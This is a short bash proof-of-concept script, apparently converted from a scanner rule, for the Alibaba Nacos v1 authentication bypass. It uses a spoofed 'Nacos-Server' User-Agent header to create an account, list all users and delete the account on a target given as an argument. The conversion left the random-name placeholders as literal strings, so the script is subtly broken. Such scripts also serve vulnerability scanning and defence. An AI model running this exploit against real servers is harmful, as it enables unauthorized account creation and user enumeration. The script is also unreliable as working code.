#!/bin/bash
# Converted from pocs\alibaba-nacos-v1-auth-bypass.yml

r1="randomLowercase(16)"
r2="randomLowercase(16)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/nacos/v1/auth/users/?username=$r1&password=$r2" "User-Agent:Nacos-Server"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/nacos/v1/auth/users/?pageNo=1&pageSize=999" "User-Agent:Nacos-Server"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe DELETE "$1/nacos/v1/auth/users/?username=$r1" "User-Agent:Nacos-Server"
